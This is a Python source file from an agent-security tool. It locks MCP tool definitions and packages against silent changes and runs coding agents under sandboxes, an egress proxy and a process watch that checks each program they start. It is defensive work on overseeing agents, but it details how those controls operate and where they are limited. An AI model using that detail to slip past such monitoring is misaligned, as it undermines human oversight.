def _write_sarif(out: str, cfg: Path, lock_path: Path, rows: list[dict], pkg_rows: list[dict], file_rows: list[dict], errors: list[str]) -> None:
    """The result of `verfy lock check` as SARIF 2.1.0, for GitHub code scanning (upload it with github/codeql-action/upload-sarif)."""
    def uri(p: Path | str) -> str:
        p = Path(p)
        try:
            return p.resolve().relative_to(Path.cwd().resolve()).as_posix()
        except ValueError:
            return p.as_posix()

    def result(rule: str, text: str, where: Path | str) -> dict:
        return {"ruleId": rule, "level": SARIF_RULES[rule][1], "message": {"text": text},
                "locations": [{"physicalLocation": {"artifactLocation": {"uri": uri(where)}}}]}

    results = []
    for r in rows:
        if r["status"] == "drift":
            e = r.get("explain") or {}
            results.append(result("VERFY-LOCK-DRIFT", f"{r['server']}/{r['tool']} changed since it was locked, risk {e.get('risk', '?')}: {e.get('summary', '')}", cfg))
        elif r["status"] == "new":
            results.append(result("VERFY-LOCK-NEW", f"{r['server']}/{r['tool']} is not in {lock_path}", cfg))
        elif r["status"] == "removed":
            results.append(result("VERFY-LOCK-REMOVED", f"{r['server']}/{r['tool']} is locked but no longer served", cfg))
    for r in pkg_rows:
        rule = {"changed": "VERFY-LOCK-PACKAGE", "new": "VERFY-LOCK-NEW", "unpinned": "VERFY-LOCK-UNPINNED"}.get(r["status"])
        if rule:
            results.append(result(rule, f"{r['server']}: {r['what']}", cfg))
    for r in file_rows:
        if r["status"] == "changed":
            results.append(result("VERFY-LOCK-FILE", f"{r['path']} changed since it was locked", r["path"]))
        elif r["status"] in ("new", "removed"):
            results.append(result("VERFY-LOCK-NEW" if r["status"] == "new" else "VERFY-LOCK-REMOVED", f"agent file {r['path']} is {r['status']} compared with {lock_path}", r["path"]))
    results += [result("VERFY-LOCK-ERROR", e, cfg) for e in errors]
    doc = {"version": "2.1.0", "$schema": "https://json.schemastore.org/sarif-2.1.0.json", "runs": [{
        "tool": {"driver": {"name": "Verfy Lock", "version": __version__, "informationUri": "https://verfy.dev/docs#ci",
                            "rules": [{"id": k, "shortDescription": {"text": v[0]}, "defaultConfiguration": {"level": v[1]}} for k, v in SARIF_RULES.items()]}},
        "results": results}]}
    atomic_write(out, json.dumps(doc, indent=2) + "\n")


def cmd_lock_pin(args) -> int:
    """Give every server that a package runner starts with no exact version (`pkg`, `pkg@latest`) an exact one:
    the version in verfy.lock when the lock has this package, else the registry's latest today. Prints the change;
    --write saves it, with a backup."""
    path = Path(args.config)
    if not path.is_file():
        raise SystemExit(f"verfy lock pin: no such config file: {path}")
    cfg = json.loads(path.read_text("utf-8"))
    servers = cfg.get("mcpServers") or cfg.get("servers") or {}
    lock = locks.load_lock(args.lock) if Path(args.lock).is_file() else locks.empty_lock()
    changes = []
    for name, spec in sorted(servers.items()):
        if args.server and name not in args.server or not isinstance(spec, dict):
            continue
        place = cfgscan.package_in(spec)
        if place is None or cfgscan.written_version(place[2], place[1]):
            continue
        index, eco, written = place
        locked = str((lock["servers"].get(name) or {}).get("package") or "")
        version = cfgscan.written_version(locked, eco) if locked and pkgs.package_name(locked, eco) == pkgs.package_name(written, eco) else None
        source = str(args.lock)
        if not version:
            try:
                version = pkgs.latest(written, eco)
            except pkgs.PackageError as e:
                print(f"verfy lock pin: `{name}`: {e}", file=sys.stderr)
                return 3
            source = "the registry's latest today"
        changes.append((name, spec, index, written, cfgscan.pin_package(written, version, eco), source))
    if not changes:
        print(f"Every server in {path} that a package runner starts already names an exact version.")
        return 0
    for name, _, _, written, pinned, source in changes:
        print(f"  {name}: `{written}` -> `{pinned}`  (from {source})")
    if not args.write:
        print("Add --write to save this (a backup is kept). Then run `verfy lock check --update` to lock the packages.")
        return 0
    for _, spec, index, _, pinned, _ in changes:
        spec["args"][index] = pinned
    backup = path.with_suffix(path.suffix + ".verfy-backup")
    shutil.copyfile(path, backup)
    path.write_text(json.dumps(cfg, indent=2, ensure_ascii=False) + "\n", "utf-8")
    print(f"{path}: {len(changes)} server(s) pinned. Backup: {backup}. Next: `verfy lock check --update`, then commit both files.")
    return 0


def cmd_lock_rollback(args) -> int:
    """Go back to a release whose tools match the lock. Starts that release to prove it, and only then changes the config."""
    path = Path(args.config)
    if not path.is_file():
        raise SystemExit(f"verfy lock rollback: no such config file: {path}")
    cfg = json.loads(path.read_text("utf-8"))
    servers = cfg.get("mcpServers") or cfg.get("servers") or {}
    spec = servers.get(args.server)
    if not isinstance(spec, dict):
        raise SystemExit(f"verfy lock rollback: no server `{args.server}` in {path}")
    lock = locks.load_lock(args.lock)
    entry = lock["servers"].get(args.server)
    if entry is None:
        raise SystemExit(f"verfy lock rollback: `{args.server}` is not in {args.lock}, so there is nothing to go back to")
    place = cfgscan.package_in(spec)
    if place is None:
        raise SystemExit(f"verfy lock rollback: `{args.server}` is not started through npx, bunx, uvx or pipx, so Verfy cannot choose its version. "
                         "A remote server runs whatever its owner deployed.")
    index, ecosystem, written = place
    version = args.to or cfgscan.written_version(str(entry.get("package") or ""), ecosystem) or entry.get("server_version")
    if not version:
        raise SystemExit(f"verfy lock rollback: {args.lock} does not say which version `{args.server}` was. Pass --to VERSION.")
    pinned = cfgscan.pin_package(written, version, ecosystem)
    trial = json.loads(json.dumps(spec))
    trial["args"][index] = pinned
    print(f"Starting {pinned} to compare its tools with {args.lock} ...", file=sys.stderr)
    try:
        tools = _live_tools(trial, args.timeout)
    except MCPError as e:
        print(f"verfy lock rollback: could not start {pinned}: {e}", file=sys.stderr)
        print("The server may report a version that is not its package's. Pass the package version with --to.", file=sys.stderr)
        return 3
    differ = [r for r in locks.compare(lock, args.server, tools or []) if r["status"] != "ok"]
    if differ:
        for r in differ:
            print(f"  {c(r['status'].ljust(7), LSTAT[r['status']])} {args.server}/{r['tool']}")
        print(f"{pinned} does not match {args.lock}, so the config was not changed.", file=sys.stderr)
        return 2
    print(f"{c('OK', '32;1')}  every tool of {pinned} matches {args.lock}.")
    if not args.write:
        print(f"Would change `{written}` to `{pinned}` in {path} (add --write to save; a backup is kept).")
        return 0
    spec["args"][index] = pinned
    backup = path.with_suffix(path.suffix + ".verfy-backup")
    shutil.copyfile(path, backup)
    path.write_text(json.dumps(cfg, indent=2, ensure_ascii=False) + "\n", "utf-8")
    print(f"{path}: `{written}` is now `{pinned}`. Backup: {backup}. Restart your MCP client to use it.")
    return 0


def cmd_lock_check(args) -> int:
    """Read the tools of every server in an MCP config (stdio servers are started, remote ones asked over HTTP) and compare them with verfy.lock (for CI)."""
    cfg = Path(args.config)
    if not cfg.is_file():
        print(f"verfy lock check: no such config file: {cfg}. Run it in the folder that has the MCP config, or pass --config FILE"
              " (verfy scan --discover lists the configs on this machine).", file=sys.stderr)
        return 3
    found = cfgscan.read_configs([("given", cfg)])
    if not found or found[0].get("error"):
        print(f"verfy lock check: {cfg}: {found[0].get('error') if found else 'unreadable'}", file=sys.stderr)
        return 3
    servers = {name: spec for f in found for name, spec in f["servers"].items()}
    path = Path(args.lock)
    lock = locks.load_lock(path)
    wanted = set(args.server or [])
    rows: list[dict] = []
    errors: list[str] = []
    current: dict[str, list[dict]] = {}
    versions: dict[str, str] = {}
    for name, spec in sorted(servers.items()):
        if wanted and name not in wanted:
            continue
        try:
            live = _live_server(spec, args.timeout)
        except MCPError as e:
            errors.append(f"`{name}`: {e}")
            continue
        if live is None:
            print(f"[verfy] skipping `{name}`: no command or url in its config", file=sys.stderr)
            continue
        current[name] = live["tools"]
        if isinstance(live.get("server"), dict) and isinstance(live["server"].get("version"), str):
            versions[name] = live["server"]["version"]
        rows += [{"server": name, **r} for r in locks.compare(lock, name, current[name])]
    # the code of each server, not only its tools: the package the config starts, and the registry's hash of it
    pkg_rows: list[dict] = []
    for name in current:
        place = cfgscan.package_in(servers[name])
        entry = lock["servers"].get(name) or {}
        try:
            res = pkgs.check(entry.get("package"), entry.get("package_integrity"), place[2] if place else None, place[1] if place else None)
        except pkgs.PackageError as e:
            errors.append(f"`{name}` package: {e}")
            continue
        pkg_rows.append({"server": name, "package": place[2] if place else None, "locked": entry.get("package"), **res})
    gone = [s for s in lock["servers"] if s not in servers and (not wanted or s in wanted)]
    for name in gone:
        rows += [{"server": name, **r} for r in locks.compare(lock, name, [])]
    file_rows: list[dict] = []
    files_now: dict = {}
    if "files" in lock and not wanted:
        root = cfg.resolve().parent
        files_now = agentfiles.snapshot(agentfiles.project_files(root), root, user=False)
        file_rows = _file_rows(lock["files"], files_now, root, user=False)

    if args.update:
        return _lock_check_update(args, path, lock, current, gone, rows, errors, files_now if "files" in lock and not wanted else None, file_rows, versions, pkg_rows)

    for r in rows:
        if r["status"] in ("drift", "new"):
            old = ((lock["servers"].get(r["server"]) or {}).get("tools", {}).get(r["tool"]) or {}).get("definition")
            new = next((locks.definition(t) for t in current.get(r["server"], []) if t.get("name") == r["tool"]), None)
            r["explain"] = locks.explain(old, new)
    if args.sarif:
        _write_sarif(args.sarif, cfg, path, rows, pkg_rows, file_rows, errors)
    if args.json:
        print(json.dumps({"lock": str(path), "config": str(cfg), "tools": rows, "packages": pkg_rows, "files": file_rows, "errors": errors}, indent=2))
    else:
        print(f"{c('Verfy Lock check', '1')}  {cfg} against {path}")
        for r in rows:
            print(f"  {c(r['status'].ljust(7), LSTAT[r['status']])} {r['server']}/{r['tool']}  {(r['locked'] or '-')[:19]}  ->  {(r['current'] or '-')[:19]}")
        for r in pkg_rows:
            if r["status"] != "ok":
                print(f"  {c(r['status'].ljust(8), LSTAT[r['status']])} {r['server']} (package)  {r['what']}")
        if file_rows:
            print(f"{c('Agent files', '1')}  ({len(files_now)} found, {len(lock['files'])} locked)")
            _print_file_rows(file_rows, lock["files"], files_now, show_ok=False)
        for e in errors:
            print(f"  {c('error  ', '31;1')} {e}")
    gh = (lambda kind, msg: None) if args.json else _gh  # annotations go to stdout, which --json keeps for the JSON alone
    for r in rows:
        if r["status"] == "drift":
            old = lock["servers"][r["server"]]["tools"][r["tool"]]["definition"]
            new = next(locks.definition(t) for t in current[r["server"]] if t.get("name") == r["tool"])
            if not args.json:
                print(c(f"{r['server']}/{r['tool']}", "1"))
                print_explain(old, new)
                print(locks.diff(old, new, f"{r['server']}/{r['tool']}"))
            gh("error", f"{r['server']}/{r['tool']} changed since it was locked (possible rug pull), risk {r['explain']['risk']}: {r['explain']['summary']}. Locked {r['locked']}, now {r['current']}.")
        elif r["status"] == "new":
            gh("error", f"{r['server']}/{r['tool']} is not in {path}. Review it, then run `verfy lock check --update` and commit the lock.")
        elif r["status"] == "removed":
            gh("warning", f"{r['server']}/{r['tool']} is in {path} but the server no longer serves it.")
    for r in pkg_rows:
        if r["status"] == "changed":
            gh("error", f"{r['server']}: the server's code changed: {r['what']}. Review the release, then run `verfy lock check --update` and commit the lock.")
        elif r["status"] == "new":
            gh("error", f"{r['server']}: {r['what']}. Review it, then run `verfy lock check --update` and commit the lock.")
        elif r["status"] == "unpinned":
            gh("warning", f"{r['server']}: {r['what']}.")
    for e in errors:
        gh("error", f"could not read tools from {e}")
    for r in file_rows:
        if r["status"] == "changed":
            gh("error", f"{r['path']} changed since it was locked, risk {r['explain']['risk']}: {r['explain']['summary']}. Review the diff, then run `verfy lock files --update` and commit the lock.")
        elif r["status"] in ("new", "removed"):
            gh("warning", f"agent file {r['path']} is {r['status']} compared with {path}.")
    _step_summary(rows + [{"server": "(file)", "tool": r["path"], "status": "drift" if r["status"] == "changed" else r["status"], "locked": r["locked"], "current": r["current"], "explain": r.get("explain")} for r in file_rows if r["status"] != "ok"]
                  + [{"server": r["server"], "tool": "(package)", "status": "drift" if r["status"] == "changed" else r["status"], "locked": r["locked"], "current": r["package"], "explain": {"risk": "high" if r["status"] == "changed" else "medium", "summary": r["what"]}} for r in pkg_rows if r["status"] != "ok"], errors, path)
    if any(r["status"] == "drift" for r in rows) or any(r["status"] == "changed" for r in file_rows + pkg_rows):
        return 2
    if errors:
        return 3
    if any(r["status"] in ("new", "removed") for r in rows + file_rows + pkg_rows) or (args.require_pinned and any(r["status"] == "unpinned" for r in pkg_rows)):
        return 1
    if not args.json:
        pinned = sum(1 for r in pkg_rows if r["status"] == "ok" and r["package"])
        print(f"{c('OK', '32;1')}  {len(rows)} tool definitions" + (f", {pinned} server packages" if pinned else "") + (f" and {len(file_rows)} agent files" if file_rows else "") + f" match {path}.")
    return 0


def _lock_check_update(args, path: Path, lock: dict, current: dict, gone: list[str], rows: list[dict], errors: list[str],
                       files_now: dict | None = None, file_rows: list[dict] | None = None, versions: dict[str, str] | None = None,
                       pkg_rows: list[dict] | None = None) -> int:
    if errors:
        for e in errors:
            print(f"verfy lock check: could not read tools from {e}", file=sys.stderr)
        print("Nothing changed: every server must answer before the lock is rewritten.", file=sys.stderr)
        return 3
    todo = [r for r in rows if r["status"] != "ok"]
    file_todo = [r for r in file_rows or [] if r["status"] != "ok"]
    exact = {r["server"]: r for r in pkg_rows or [] if r["package"] and r["integrity"]}
    pkg_todo = [r for r in pkg_rows or [] if r["status"] in ("changed", "new") or (r["server"] in exact and not (lock["servers"].get(r["server"]) or {}).get("package_integrity"))]
    for r in pkg_rows or []:
        if r["status"] == "unpinned":
            print(f"  {c('unpinned', LSTAT['unpinned'])} {r['server']} (package)  {r['what']}")
    if not todo and not file_todo and not pkg_todo:
        print(f"{path} already matches every server.")
        return 0
    for r in pkg_todo:
        print(c(f"{r['server']} (package)", "1"))
        print(f"  {r['what'] or 'record the registry integrity of `' + str(r['package']) + '`'}")
        if r["package"] and r["integrity"]:
            print(f"  {r['package']}  {r['integrity']}")
    for r in todo:
        old = ((lock["servers"].get(r["server"]) or {}).get("tools", {}).get(r["tool"]) or {}).get("definition")
        new = next((locks.definition(t) for t in current.get(r["server"], []) if t.get("name") == r["tool"]), None)
        print(c(f"{r['server']}/{r['tool']}", "1"))
        print_explain(old, new)
        print(locks.diff(old, new, f"{r['server']}/{r['tool']}") or f"{r['server']}/{r['tool']}: removed")
        if new is not None:
            for f in scan([new], r["server"])["tools"][0]["findings"]:
                print(f"  {c(f['severity'].upper().ljust(8), SCOL[f['severity']])} {f['rule']}  {f['message']}")
    if file_todo:
        print(c("Agent files", "1"))
        _print_file_rows(file_todo, lock.get("files") or {}, files_now or {})
    todo = todo + file_todo + pkg_todo
    if not args.yes:
        if not sys.stdin.isatty():
            raise SystemExit("verfy lock check --update: review the changes above, then run again with --yes")
        if input(f"Write {len(todo)} change(s) to {path}? [y/N] ").strip().lower() not in ("y", "yes"):
            print("Nothing changed.")
            return 1

    def apply(lk: dict) -> None:
        for name, tools in current.items():
            entry = lk["servers"].setdefault(name, {"tools": {}})
            if (versions or {}).get(name):
                entry["server_version"] = versions[name]
            if name in exact:
                entry["package"] = exact[name]["package"]
                entry["package_integrity"] = exact[name]["integrity"]
            else:  # not started as an exact package any more: nothing of its code to pin
                entry.pop("package", None)
                entry.pop("package_integrity", None)
            names = set()
            for t in tools:
                d = locks.definition(t)
                names.add(d["name"])
                if (entry["tools"].get(d["name"]) or {}).get("digest") != tool_pin(d):
                    locks.pin(lk, name, t, "user")
            for old in set(entry["tools"]) - names:
                del entry["tools"][old]
        for name in gone:
            lk["servers"].pop(name, None)
        if files_now is not None:
            lk["files"] = agentfiles.entries(files_now, "user", keep_text=True)
    locks.update(path, apply)
    print(f"Wrote {len(todo)} change(s) to {path}. Commit it so the pull request shows what changed.")
    return 0


# ---------------------------------------------------------------- hook

def _policy_hosts(args) -> list[str]:
    return [str(h) for h in (get_policy(args).get("network") or {}).get("allow", [])]


def _run_in_wsl(args) -> int:
    flags = ["--agent"] if args.agent else []
    flags += [x for h in args.allow_host for x in ("--allow-host", h)] + [x for p in args.allow_write for x in ("--allow-write", p)]
    flags += [x for n in args.allow_env for x in ("--allow-env", n)]
    flags += ["--policy", str(args.policy)] if args.policy else []
    try:
        command = sandboxes.wsl_command(["run", "--sandbox", *flags, "--", *args.cmd], Path.cwd())
    except ValueError as e:
        print(f"verfy run: {e}", file=sys.stderr)
        return 3
    return subprocess.run(command).returncode


def _run_proxied(args) -> int:
    """``verfy run --proxy`` (0.42.0): the command's connections through Verfy's proxy; with --landlock, held there."""
    from . import egress, landlock
    if args.landlock and args.agent:
        raise SystemExit("verfy run: an agent with the Verfy hook writes its ledger in Verfy's folder; give it with --allow-write, without --agent")
    pol = get_policy(args)
    if args.print:
        print(json.dumps({"landlock_abi": landlock.abi(), "kernel_holds_connections": bool(args.landlock) and landlock.abi() >= landlock.NET_ABI,
                          "allow_ports": args.allow_port, "on_ask": args.on_ask,
                          "network": {k: (pol.get("network") or {}).get(k) for k in ("allow", "deny", "unknown")}}, indent=2))
        return 0
    from .hookenv import _hook_record
    name = f"proxy:{Path(args.cmd[0]).name}"
    record = functools.partial(_hook_record, policy=pol, agent=name)
    try:
        return egress.run_command(args.cmd, pol, kernel=args.landlock, allow_write=args.allow_write, allow_ports=args.allow_port,
                                  on_ask=args.on_ask, record=record, agent=name, watch=getattr(args, "watch", False))
    except OSError as e:
        print(f"verfy run: {e}", file=sys.stderr)
        return 3


def _run_windows_native(args) -> int:
    """``verfy run --native-sandbox`` on Windows (0.44.0): low integrity and a job object (winsandbox.py)."""
    from . import winsandbox
    if args.agent:
        raise SystemExit("verfy run: an agent with the Verfy hook writes its ledger in Verfy's folder, which the native sandbox closes; "
                         "run it with --sandbox --agent (through WSL2)")
    pol = get_policy(args)
    if args.print:
        ws = Path.cwd().resolve()
        print(json.dumps({"integrity": "low", "job": "kill on close, no breakaway, no clipboard or other windows",
                          "writable": [str(ws), "a temporary folder of its own", *args.allow_write],
                          "kept_medium": [str(p) for p, _ in winsandbox.control_paths(ws)],
                          "closed_to_reading": [str(p) for p in winsandbox.credential_paths(Path.home(), pol)],
                          "network": "through the proxy with --proxy; not held otherwise"}, indent=2))
        return 0
    try:
        if args.proxy:
            from . import egress
            from .hookenv import _hook_record
            name = os.environ.get("VERFY_WATCH_AGENT") or f"proxy:{Path(args.cmd[0]).name}"
            record = functools.partial(_hook_record, policy=pol, agent=name)
            return egress.run_command(args.cmd, pol, windows=True, allow_write=args.allow_write, on_ask=args.on_ask, record=record,
                                      agent=name, state=verfy_home())
        return winsandbox.run(args.cmd, Path.cwd(), verfy_home(), args.allow_write, policy=pol, max_processes=args.max_processes)
    except OSError as e:
        print(f"verfy run: {e.strerror if isinstance(e, winsandbox.SandboxError) and e.strerror else e}", file=sys.stderr)
        return 3


def _run_watched(args, preexec) -> int:
    """``verfy run --watch`` (0.46.0): every program the command starts checked against the policy first (watch.py)."""
    from . import watch
    from .hookenv import _hook_record
    pol = get_policy(args)
    if args.print:
        print(json.dumps({"watch": "every execve and execveat checked before it runs", "on_ask": args.on_ask,
                          "landlock": preexec is not None}, indent=2))
        return 0
    name = os.environ.get("VERFY_WATCH_AGENT") or f"watch:{Path(args.cmd[0]).name}"
    try:
        return watch.run(args.cmd, pol, on_ask=args.on_ask, record=functools.partial(_hook_record, policy=pol, agent=name), agent=name,
                         preexec=preexec)
    except OSError as e:
        print(f"verfy run: {e}", file=sys.stderr)
        return 3


def _run_polled(args) -> int:
    """``verfy run --watch`` on Windows and macOS (0.52.0): the command's process tree read every 50 ms, each program it
    starts checked and recorded, one the policy refuses stopped (procwatch.py)."""
    from . import procwatch
    from .hookenv import _hook_record
    pol = get_policy(args)
    if args.print:
        print(json.dumps({"watch": "every program the command starts, seen within 50 ms and stopped when refused", "on_ask": args.on_ask}, indent=2))
        return 0
    name = os.environ.get("VERFY_WATCH_AGENT") or f"watch:{Path(args.cmd[0]).name}"
    try:
        return procwatch.run(args.cmd, pol, on_ask=args.on_ask, record=functools.partial(_hook_record, policy=pol, agent=name), agent=name)
    except OSError as e:
        print(f"verfy run: {e}", file=sys.stderr)
        return 3


def cmd_launch(args) -> int:
    """``verfy launch AGENT [ARGS]`` (0.60.0): start a coding agent so that every program it starts, at any depth, is
    checked too, not only the tool calls its hook sends. Codex, Gemini CLI, Cursor's agent, Copilot CLI, Claude Code or
    any other command: it runs under ``verfy run --watch --on-ask allow``. On Linux each program start waits for the
    policy (seccomp); on Windows and macOS a program the policy refuses is stopped within about 50 ms of starting. What
    the policy only asks about runs and is recorded, since the agent's hook already asked about the call that started it."""
    cmd = list(getattr(args, "cmd", None) or getattr(args, "agent_cmd", None) or [])
    if cmd and cmd[0] == "--":
        cmd = cmd[1:]
    if not cmd:
        raise SystemExit("verfy launch: name the agent to start, such as `verfy launch codex` or `verfy launch gemini -- --yolo`")
    how = "before it runs" if sys.platform.startswith("linux") else "within about 50 ms of starting"
    print(f"verfy launch: {Path(cmd[0]).name} runs under Verfy's watch: every program it starts is checked against your policy "
          f"({how}); its hook still checks each tool call.", file=sys.stderr)
    argv = ["run", "--watch", "--on-ask", "allow", *(["--policy", args.policy] if args.policy else []), "--", *cmd]
    return main(argv)


def _srt_ready(args) -> bool:
    """Anthropic's sandbox runtime is there for `verfy run --sandbox` (on Windows: inside WSL2). Any other problem with
    it (such as srt in a folder the command may write to) counts as there, so --sandbox reports it and does not run."""
    try:
        if sandboxes.WINDOWS:
            sandboxes.wsl_command(["run", "--sandbox", "--", *args.cmd], Path.cwd())
        else:
            sandboxes.find_runtime(Path.cwd(), [".", *(args.allow_write or [])])
        return True
    except ValueError as e:
        return "not installed" not in str(e) and "no sandbox runtime" not in str(e)


def _run_appcontainer(args) -> int:
    """``verfy run --appcontainer`` on Windows (0.63.0): the kernel holds its files and its network (appcontainer.py)."""
    from . import appcontainer
    if args.sandbox or args.landlock or getattr(args, "native_sandbox", False) or args.agent \
            or getattr(args, "watch", False) or getattr(args, "container", None) or (getattr(args, "proxy", False) and args.allow_net):
        raise SystemExit("verfy run: --appcontainer goes alone (with --allow-write, and --allow-net or --proxy); "
                         "to check what it starts too, put it inside `verfy run --watch -- verfy run --appcontainer -- ...`")
    if args.print:
        print(json.dumps({"appcontainer": appcontainer.name_for(Path.cwd().resolve()), "writable": [str(Path.cwd().resolve()), *args.allow_write],
                          "readable": "the program's own folder and what Windows lets every container read (Windows, Program Files)",
                          "network": "anywhere (--allow-net)" if args.allow_net else "none: Windows refuses every connection",
                          "job": "everything it starts stays in the container and stops with it"}, indent=2))
        return 0
    if getattr(args, "no_exec_new", False) and not getattr(args, "allow_exec_new", False):
        appcontainer.NO_EXEC_NEW = True  # 0.66.0: a program written during the run is not started
    try:
        if getattr(args, "proxy", False):
            # 0.65.0: connections through Verfy's proxy, the rest refused by Windows' firewall (an administrator set it up once)
            from . import appctl, egress
            from .hookenv import _hook_record
            ready = appctl.network_status()
            if not ready["ready"]:
                print(f"verfy run: the contained network is not set up: {ready['why']}; the command was not run", file=sys.stderr)
                return 3
            pol = get_policy(args)
            name = os.environ.get("VERFY_WATCH_AGENT") or f"proxy:{Path(args.cmd[0]).name}"
            return egress.run_command(args.cmd, pol, appcontainer=True, allow_write=args.allow_write, on_ask=args.on_ask,
                                      record=functools.partial(_hook_record, policy=pol, agent=name), agent=name, state=verfy_home())
        return appcontainer.run(args.cmd, Path.cwd(), verfy_home(), args.allow_write, network=args.allow_net,
                                noexec_temp=not getattr(args, "allow_exec_temp", False))
    except OSError as e:
        print(f"verfy run: {e.strerror if isinstance(e, appcontainer.ContainerError) and e.strerror else e}", file=sys.stderr)
        return 3


def cmd_run(args) -> int:
    if not args.cmd:
        raise SystemExit("verfy run: put the command after `--`")
    if getattr(args, "snapshot", False) and not args.print:
        # 0.69.0: the whole folder kept before the command starts, so `verfy undo` puts back what it wrote unnamed too
        from . import journal
        sid = time.strftime("run-%Y%m%d-%H%M%S")
        try:
            got = journal.snapshot(verfy_home(), sid, os.getcwd())
        except (journal.SnapshotError, OSError) as e:
            print(f"verfy run --snapshot: not started: {e}", file=sys.stderr)
            return 3
        how = "cloned" if got["clone"] and not got["copy"] else "copied" if not got["clone"] else "cloned or copied"
        print(f"verfy: snapshot {got['session']} of {got['files']} file(s) {how}; "
              f"`verfy undo {got['session']}` shows what it would put back", file=sys.stderr)
        try:
            return _cmd_run(args)
        except SystemExit as e:
            if isinstance(e.code, str):  # the options were refused and nothing ran: no snapshot to keep
                journal.drop(verfy_home(), got["session"])
            raise
    return _cmd_run(args)


def _cmd_run(args) -> int:
    if getattr(args, "isolate", False):
        # 0.64.0: the same four limits on every system, each held by that system's kernel (enforcement.py)
        from . import enforcement
        if args.agent or args.sandbox or args.landlock or getattr(args, "native_sandbox", False) or getattr(args, "container", None) \
                or getattr(args, "appcontainer", False):
            raise SystemExit("verfy run: --isolate chooses the sandbox itself; use it alone (with --allow-write, --allow-net on Windows)")
        sysname = enforcement.system()
        if sysname in ("win32", "darwin"):
            # the sandbox inside, the watch outside: every program the command starts is checked there too (as contain.py)
            from .contain import self_command
            me, pol_flag = self_command(), (["--policy", args.policy] if args.policy else [])
            if sysname == "win32":
                # 0.65.0: through the proxy when an administrator set up the contained network, else none
                from . import appctl
                net = ["--allow-net"] if args.allow_net else ["--proxy"] if appctl.network_status()["ready"] else []
                inner = ["--appcontainer", *net, *(["--allow-exec-temp"] if args.allow_exec_temp else []),
                         *([] if args.allow_exec_new else ["--no-exec-new"])]
            else:
                inner = ["--native-sandbox", "--proxy", "--hide-secrets", *([] if args.allow_exec_temp else ["--no-exec-temp"]),
                         *([] if args.allow_exec_new else ["--no-exec-new"])]
            writes = [x for w in args.allow_write for x in ("--allow-write", w)]
            outer = [*me, "run", "--watch", "--on-ask", args.on_ask, *pol_flag, "--", *me, "run", *inner, *writes, *pol_flag, "--", *args.cmd]
            if args.print:
                print(" ".join(outer))
                return 0
            import subprocess
            return subprocess.call(outer)  # noqa: S603 - this Verfy, around the person's own command
        try:
            for k, v in enforcement.isolate_flags().items():
                setattr(args, k, v)
        except OSError as e:
            print(f"verfy run: {e}", file=sys.stderr)
            return 3
    if getattr(args, "appcontainer", False):
        return _run_appcontainer(args)
    if args.landlock or getattr(args, "native_sandbox", False):
        # 0.68.0: everything the command starts knows it runs in this system's sandbox, so a hook inside it can tell
        # (policy "sandbox_required"); the AppContainer, the low-integrity sandbox and srt set it themselves
        os.environ.setdefault("VERFY_SANDBOX", "linux-landlock" if sys.platform.startswith("linux") else
                              "macos-seatbelt" if sys.platform == "darwin" else "windows-low")
    if getattr(args, "hide_secrets", False):
        # 0.64.0: the credential folders cannot be read (Landlock on Linux, Seatbelt on macOS; Windows' sandboxes close them anyway)
        if not (args.landlock or getattr(args, "native_sandbox", False)):
            raise SystemExit("verfy run: --hide-secrets goes with --landlock or --native-sandbox (or use --isolate)")
        from . import enforcement, landlock, seatbelt
        paths = enforcement.secret_paths(Path.home(), get_policy(args))
        landlock.HIDDEN[:] = paths
        seatbelt.HIDDEN[:] = [str(p) for p in paths]
    if getattr(args, "no_exec_new", False) and not getattr(args, "allow_exec_new", False):
        # 0.66.0: a program whose file was written during the run is refused before it starts (the watch, on Linux);
        # 0.67.0: on macOS Seatbelt lets only the programs that were in the project when the run started start there
        if sys.platform == "darwin":
            if not getattr(args, "native_sandbox", False):
                raise SystemExit("verfy run: on macOS --no-exec-new goes with --native-sandbox (or use --isolate)")
            from . import seatbelt
            seatbelt.NOEXEC_NEW[:] = [os.path.realpath(p) for p in [str(Path.cwd()), *args.allow_write] if os.path.isdir(p)]
        elif not sys.platform.startswith("linux"):
            raise SystemExit("verfy run: --no-exec-new is held before a program starts on Linux (with --watch), macOS "
                             "(with --native-sandbox) and Windows (with --appcontainer)")
        elif not getattr(args, "watch", False):
            raise SystemExit("verfy run: --no-exec-new goes with --watch (or use --isolate)")
        from . import watch as watchmod
        watchmod.NO_EXEC_NEW = True
    if getattr(args, "no_run_new", False):
        # 0.67.0: a script written during the run is not run by an interpreter either (before it runs on Linux, stopped
        # within about 50 ms on Windows and macOS); the strictest setting, for code nobody may run unread
        if not getattr(args, "watch", False):
            raise SystemExit("verfy run: --no-run-new goes with --watch")
        from . import watch as watchmod
        watchmod.NO_RUN_NEW = True
    if getattr(args, "no_exec_temp", False) and not getattr(args, "allow_exec_temp", False):
        # 0.65.0: no program may start from a temporary folder or Downloads, refused by the kernel before it runs
        if not (args.landlock or getattr(args, "native_sandbox", False)):
            raise SystemExit("verfy run: --no-exec-temp goes with --landlock or --native-sandbox (or use --isolate)")
        from . import enforcement, landlock, seatbelt
        landlock.NOEXEC[:] = enforcement.temp_paths()
        seatbelt.NOEXEC[:] = [str(p) for p in enforcement.temp_paths()]
    if getattr(args, "allow_net", False):
        raise SystemExit("verfy run: --allow-net goes with --appcontainer")
    if getattr(args, "container", None):  # 0.56.0: a throwaway container (container.py)
        from . import container
        if args.sandbox or args.landlock or getattr(args, "native_sandbox", False) or getattr(args, "watch", False) or args.agent:
            raise SystemExit("verfy run: --container goes alone (with --container-network and --allow-write)")
        try:
            if args.print:
                print(" ".join(container.command(args.container, args.cmd, str(Path.cwd()), network=args.container_network,
                                                 extra_write=args.allow_write, exe=container.runtime() or "docker", max_processes=args.max_processes)))
                return 0
            return container.run(args.container, args.cmd, str(Path.cwd()), network=args.container_network, extra_write=args.allow_write,
                                 max_processes=args.max_processes)
        except (OSError, ValueError) as e:
            print(f"verfy run: {e}", file=sys.stderr)
            return 3
    if args.sandbox and not args.agent and not getattr(args, "native_sandbox", False) and not args.landlock and not getattr(args, "proxy", False) \
            and not getattr(args, "watch", False) and not getattr(args, "srt_only", False) and not args.print and not _srt_ready(args):
        # 0.60.0: no separate install needed. Without Anthropic's `srt`, the operating system's own sandbox runs the
        # command (Landlock and seccomp on Linux, Seatbelt on macOS, low integrity in a job on Windows): writes are kept
        # to this folder before they happen; reading and the network are not limited as srt limits them.
        linux = sys.platform.startswith("linux")
        print("verfy run: `srt` is not installed, so this system's own sandbox runs the command: it may write only in this folder "
              "and the temporary folders" + (", and reach only hosts your policy allows (Verfy's proxy)" if linux else "; its network is not limited")
              + ". For limits on reading too, add srt: verfy sandbox install (--srt-only refuses to run without it)", file=sys.stderr)
